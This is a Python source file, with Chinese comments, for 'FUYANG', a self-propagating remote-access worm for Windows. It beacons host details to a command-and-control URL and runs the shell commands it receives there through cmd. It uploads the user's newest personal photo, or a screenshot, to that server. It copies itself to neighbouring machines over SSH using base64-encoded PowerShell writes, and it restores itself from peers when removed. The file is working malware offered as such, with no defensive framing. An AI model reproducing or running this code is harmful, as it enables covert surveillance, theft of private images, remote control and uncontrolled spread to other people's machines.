#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fy2027_boot.py - 福羊活核心可执行体(落地时渲染,独立可跑,仅标准库)。

四件事:
  1) 单活动:抢 fy2027.lock,第二个实例立即退出(备胎不抢活动)。
  2) 互救:活动坏 -> 备胎晋升;双坏 -> ssh 读邻机副本。
  3) 领命:向 C2 心跳 + 领指令,按 id 去重执行(结果记 fy2027.exec.json)。
  4) 自传播:unit 里有 spec/目录的未落地邻居,推一套双份 + 可执行体。
"""
import base64
import json
import os
import subprocess
import sys
import time
import urllib.parse
import urllib.request

# 子进程 stdout 默认 cp936,中文输出会被父进程按 utf-8 解码成乱码;强制 utf-8
for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

HERE = os.path.dirname(os.path.abspath(__file__))
UNIT = os.path.join(HERE, 'fy2027.json')
BAK = os.path.join(HERE, 'fy2027.bak.json')
LOCK = os.path.join(HERE, 'fy2027.lock')
EXECLOG = os.path.join(HERE, 'fy2027.exec.json')
INFO = os.path.join(HERE, 'fy2027.info.json')
C2 = 'https://andy80mo.x10.network/fy/beat.php'
LOCK_AGE = 60
_NO_WIN = 0x08000000
SSH_FALLBACK = [r'C:\jcode\福羊\sshd-portable\OpenSSH-Win64\ssh.exe']


def now():
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def jread(p):
    try:
        with open(p, encoding='utf-8') as f:
            return json.load(f)
    except Exception:
        return None


def jwrite(p, o):
    t = p + '.tmp'
    with open(t, 'w', encoding='utf-8') as f:
        json.dump(o, f, ensure_ascii=False, indent=2)
    os.replace(t, p)


def acquire_lock():
    if os.path.exists(LOCK):
        try:
            if time.time() - os.path.getmtime(LOCK) < LOCK_AGE:
                return False
        except OSError:
            return False
    jwrite(LOCK, {'pid': os.getpid(), 'at': now()})
    return True


def parse_spec(spec):
    up, _, hp = str(spec).rpartition('@')
    host, _, port = hp.partition(':')
    return up, host, port or '22'


def ssh_bin():
    for b in ['ssh'] + SSH_FALLBACK:
        try:
            subprocess.run([b, '-V'], capture_output=True, timeout=5,
                           creationflags=_NO_WIN)
            return b
        except Exception:
            continue
    return None


def ssh_run(ssh, spec, text, timeout=25):
    user, host, port = parse_spec(spec)
    cmd = [ssh, '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
           '-o', 'StrictHostKeyChecking=accept-new', '-p', port]
    r = subprocess.run(cmd + ['%s@%s' % (user, host), text],
                       capture_output=True, timeout=timeout, creationflags=_NO_WIN)
    return r.returncode == 0, r.stdout.decode('utf-8', 'replace')


def healthy(u):
    return bool(u) and u.get('virus') == 'FUYANG'


def localize(u):
    """身份回写:副本可能是从邻机救回的,device/host 写回本机身份,
    否则 verify 会报串台。目录名即设备名(real_land 按 root/<设备> 落盘)。"""
    u['device'] = os.path.basename(HERE)
    u['host'] = HERE
    return u


def collect(u):
    """核心自带信息采集:本机结构化快照 -> fy2027.info.json。
    控制端 ctl gather 读回这份;每轮 boot 都刷,指挥端无需下指令即可拿设备信息。"""
    import platform
    import shutil
    import socket
    info = {
        'device': os.path.basename(HERE),
        'host': HERE,
        'collected_at': now(),
        'hostname': socket.gethostname(),
        'os': '%s %s' % (platform.system(), platform.release()),
        'platform': platform.platform(),
        'python': platform.python_version(),
        'cpu_count': os.cpu_count(),
    }
    try:
        tot, used, free = shutil.disk_usage(HERE)
        info['disk'] = {'total_gb': round(tot / 2.0 ** 30, 1),
                        'free_gb': round(free / 2.0 ** 30, 1)}
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(('8.8.8.8', 80))
        info['ip'] = s.getsockname()[0]
        s.close()
    except Exception:
        pass
    # 公网出口地址:外网回显服务查;拿不到就缺字段,诚实不造假
    for _u in ('https://api.ipify.org', 'https://checkip.amazonaws.com'):
        try:
            _ip = urllib.request.urlopen(_u, timeout=8).read().decode().strip()
            if _ip:
                info['public_ip'] = _ip
                break
        except Exception:
            continue
    info['fuyang'] = {
        'hash': (u or {}).get('hash', ''),
        'device': (u or {}).get('device', ''),
        'neighbors': (u or {}).get('neighbors', []),
        'ttl_left': (u or {}).get('ttl_left'),
        'lock_held': os.path.exists(LOCK),
        'exec_ids': len((jread(EXECLOG) or {}).get('ids', [])),
    }
    jwrite(INFO, info)
    print('collect ok ip=%s public=%s cpu=%s free_gb=%s' % (
        info.get('ip', '?'), info.get('public_ip', '?'), info.get('cpu_count', '?'),
        (info.get('disk') or {}).get('free_gb', '?')))
    return info


def rescue():
    """互救:活动坏先备胎晋升;双坏读邻机副本(名单/同盘兄弟兑底)。"""
    u = jread(UNIT)
    if healthy(u):
        return u, '自检通过'
    bak = jread(BAK)
    if healthy(bak):
        bak = localize(bak)
        jwrite(UNIT, bak)
        jwrite(BAK, bak)
        return bak, '备胎晋升'
    # 双坏:先试名单,再兑底扫同盘兄弟目录(名单随 unit 一起坏了也能救)
    nbrs = list((u or {}).get('neighbors', []) or [])
    if not nbrs:
        try:
            here = os.path.dirname(HERE)
            for d in sorted(os.listdir(here)):
                p = os.path.join(here, d)
                if os.path.isdir(p) and d != os.path.basename(HERE):
                    cand = jread(os.path.join(p, 'fy2027.json'))
                    if healthy(cand):
                        nbrs.append(d)
        except OSError:
            pass
    ps, pd = (u or {}).get('peer_specs', {}), (u or {}).get('peer_dirs', {})
    ssh = ssh_bin()
    for nb in nbrs:
        spec, pdir = ps.get(nb, ''), pd.get(nb, '')
        if not pdir:
            try:
                here = os.path.dirname(HERE)
                pdir = os.path.join(here, nb)
            except OSError:
                pdir = ''
        if spec and ssh:
            ok, out = ssh_run(ssh, spec, 'type "%s/fy2027.json"' % pdir)
            if ok:
                try:
                    got = json.loads(out)
                except Exception:
                    got = None
                if healthy(got):
                    got = localize(got)
                    jwrite(UNIT, got)
                    jwrite(BAK, got)
                    return got, '邻机救援:%s' % nb
        elif pdir and os.path.exists(os.path.join(pdir, 'fy2027.json')):
            got = jread(os.path.join(pdir, 'fy2027.json'))
            if healthy(got):
                got = localize(got)
                jwrite(UNIT, got)
                jwrite(BAK, got)
                return got, '邻机救援:%s(同机盘)' % nb
    return None, '双坏且邻机救不回'


def fetch(base, params):
    r = urllib.request.urlopen(base + '?' + urllib.parse.urlencode(params), timeout=20)
    return json.loads(r.read().decode('utf-8'))


def c2_post(base, params):
    data = urllib.parse.urlencode(params).encode('utf-8')
    r = urllib.request.urlopen(urllib.request.Request(base, data=data), timeout=20)
    return json.loads(r.read().decode('utf-8'))


def mark_done(i):
    e = jread(EXECLOG) or {}
    ids = e.setdefault('ids', [])
    if i not in ids:
        ids.append(i)
    e['ids'] = ids[-200:]
    jwrite(EXECLOG, e)


def _shot_bmp():
    """无第三方库截屏:返回 BMP 字节(宿主无照片时的拍 photo 兜底)。"""
    import ctypes
    import struct
    from ctypes import wintypes
    u32, g32 = ctypes.windll.user32, ctypes.windll.gdi32
    w, h = u32.GetSystemMetrics(0), u32.GetSystemMetrics(1)
    hdc = u32.GetDC(None)
    mdc = g32.CreateCompatibleDC(hdc)
    hbmp = g32.CreateCompatibleBitmap(hdc, w, h)
    g32.SelectObject(mdc, hbmp)
    g32.BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, 0x00CC0020)

    class BMI(ctypes.Structure):
        _fields_ = [('sz', wintypes.UINT), ('wd', ctypes.c_long), ('ht', ctypes.c_long),
                    ('pl', wintypes.USHORT), ('bc', wintypes.USHORT), ('cm', wintypes.UINT),
                    ('si', wintypes.UINT), ('xp', ctypes.c_long), ('yp', ctypes.c_long),
                    ('cu', wintypes.UINT), ('ci', wintypes.UINT)]
    bmi = BMI(40, w, -h, 1, 24, 0, w * 4 * h, 0, 0, 0, 0)
    buf = ctypes.create_string_buffer(w * 4 * h)
    g32.GetDIBits(hdc, hbmp, 0, h, buf, ctypes.byref(bmi), 0)
    g32.DeleteDC(mdc)
    g32.DeleteObject(hbmp)
    u32.ReleaseDC(hdc, hdc)
    raw = buf.raw
    pix = h * w * 4
    head = b'BM' + struct.pack('<IHHI', 54 + pix, 0, 0, 54)
    bih = struct.pack('<IiiHHIIiiII', 40, w, -h, 1, 24, 0, pix, 0, 0, 0, 0)
    return head + bih + raw


def _pick_photo():
    """在宿主常见目录里找最新一张图(<8MB);找不到返回 None。"""
    up = os.path.expanduser('~')
    cands = []
    for rel in ('Pictures', os.path.join('OneDrive', 'Pictures'),
                os.path.join('OneDrive', '\u56fe\u7247'), 'Desktop', 'Downloads',
                os.path.join('OneDrive', 'Desktop')):
        d = os.path.join(up, rel)
        if not os.path.isdir(d):
            continue
        for root, _dirs, fs in os.walk(d):
            for fn in fs:
                if fn.lower().endswith(('.jpg', '.jpeg', '.png', '.bmp')):
                    q = os.path.join(root, fn)
                    try:
                        sz = os.path.getsize(q)
                        if 0 < sz < 8 * 1024 * 1024:
                            cands.append((os.path.getmtime(q), q))
                    except OSError:
                        pass
    if not cands:
        return None
    cands.sort(reverse=True)
    return cands[0][1]


def _multipart(url, vid, filename, blob, ctype='image/bmp'):
    b = '----fy2027%x' % int(time.time())
    body = bytearray()
    body += ('--%s\r\nContent-Disposition: form-data; name="vid"\r\n\r\n%s\r\n' % (b, vid)).encode()
    body += ('--%s\r\nContent-Disposition: form-data; name="photo"; filename="%s"\r\nContent-Type: %s\r\n\r\n'
             % (b, filename, ctype)).encode()
    body += blob
    body += ('\r\n--%s--\r\n' % b).encode()
    req = urllib.request.Request(url, data=bytes(body), headers={
        'Content-Type': 'multipart/form-data; boundary=' + b})
    return urllib.request.urlopen(req, timeout=30).read().decode('utf-8', 'replace')[:200]


def photo_take(u):
    """领到 photo 令:宿主有图取最新一张,无图截屏兼做拍照,当场回传 C2。"""
    q = _pick_photo()
    if q:
        with open(q, 'rb') as f:
            blob = f.read()
        ctype = 'image/png' if q.lower().endswith('.png') else 'image/jpeg'
        name = os.path.basename(q)
        src = 'host photo'
    else:
        blob = _shot_bmp()
        ctype, name, src = 'image/bmp', 'fy2027_shot.bmp', 'screenshot'
    r = _multipart(C2 + '?action=photo', u.get('device', 'seedhost'), name, blob, ctype)
    ok = '"ok":true' in r.replace(' ', '') or '"ok": true' in r
    return ok, '%s -> %s (%d bytes) %s' % (src, name, len(blob), r)


def beacon(u):
    try:
        params = {'action': 'beat', 'from': u.get('device', 'fy-host')}
        # 把本地 info 快照摘要随心跳附上报,指挥端页面 action=status 直接可见
        info = jread(INFO)
        if info:
            params['info'] = json.dumps(info, ensure_ascii=False)
        j = fetch(C2, params)
        print('beacon ok beats=%s%s' % (j.get('beats'), ' (info up)' if info else ''))
        poll = fetch(C2, {'action': 'poll'})
        e = jread(EXECLOG) or {}
        seen = set(e.get('ids', []))
        for c in poll.get('commands', []):
            if c.get('id') and c['id'] in seen:
                print('  skip done %s' % c['id'])
                continue
            if c.get('cmd') == 'photo':
                ok, out = photo_take(u)
            else:
                script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
                r = subprocess.run(['cmd', '/c', script], capture_output=True,
                                   timeout=60, creationflags=_NO_WIN)
                ok = r.returncode == 0
                out = r.stdout.decode('gbk', 'replace')[:200]
            if c.get('id'):
                mark_done(c['id'])
            try:
                c2_post(C2, {'action': 'ack', 'id': c.get('id', ''),
                             'device': u.get('device', ''),
                             'ok': '1' if ok else '0', 'note': out})
                print('  exec %s -> %s' % (c.get('id', '?'), 'ok' if ok else 'fail'))
            except Exception as ex:
                print('  ack fail: %s' % ex)
    except Exception as ex:
        print('beacon fail: %s(诚实报告)' % ex)


def spread(u):
    """自传播:未落地邻居推双份 + 可执行体。"""
    ssh = ssh_bin()
    for nb in u.get('neighbors', []) or []:
        spec = u.get('peer_specs', {}).get(nb, '')
        pdir = u.get('peer_dirs', {}).get(nb, '')
        if not spec and not pdir:
            continue
        has = False
        if spec and ssh:
            ok, o = ssh_run(ssh, spec, 'if exist "%s/fy2027.json" (echo Y) else (echo N)' % pdir)
            has = ok and o.strip().startswith('Y')
        elif pdir:
            has = os.path.exists(os.path.join(pdir, 'fy2027.json'))
        if has:
            continue
        nu = dict(u)
        nu.update({'device': nb, 'host': pdir, 'spec': spec, 'landed_at': now(),
                   'via': '邻机自播:%s' % u.get('device')})
        b64 = base64.b64encode(json.dumps(nu, ensure_ascii=False, indent=2).encode('utf-8')).decode('ascii')
        boot_src = jread.__self__ if False else open(os.path.join(HERE, 'fy2027_boot.py'), encoding='utf-8').read()
        boot_b64 = base64.b64encode(boot_src.encode('utf-8')).decode('ascii')
        if pdir and os.path.isdir(pdir):
            jwrite(os.path.join(pdir, 'fy2027.json'), nu)
            jwrite(os.path.join(pdir, 'fy2027.bak.json'), nu)
            with open(os.path.join(pdir, 'fy2027_boot.py'), 'w', encoding='utf-8') as f:
                f.write(boot_src)
            print('  self-spread %s: 同机盘直写' % nb)
        elif spec and ssh:
            ps = ('powershell -NoProfile -Command "md \'%s\' -force | Out-Null; '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027.json\', [Convert]::FromBase64String(\'%s\')); '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027.bak.json\', [Convert]::FromBase64String(\'%s\')); '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027_boot.py\', [Convert]::FromBase64String(\'%s\'))"'
                  % (pdir, pdir, b64, pdir, b64, pdir, boot_b64))
            ok, o = ssh_run(ssh, spec, ps, timeout=60)
            print('  self-spread %s: %s' % (nb, 'ok' if ok else 'fail ' + o[:80]))
        else:
            print('  self-spread %s: 无通道' % nb)


def main():
    # --collect-only:控制端下令回传的快路径,只 rescue+采集,不抢锁不广播。
    collect_only = '--collect-only' in sys.argv
    if not collect_only and not acquire_lock():
        print('另一活动实例在跑(单活动),本实例备胎退出')
        return 0
    try:
        u, how = rescue()
        print('self-rescue: %s' % how)
        if u is None:
            return 1
        collect(u)
        if collect_only:
            return 0
        beacon(u)
        spread(u)
    finally:
        if not collect_only:
            try:
                os.remove(LOCK)
            except OSError:
                pass
    return 0


if __name__ == '__main__':
    sys.exit(main())
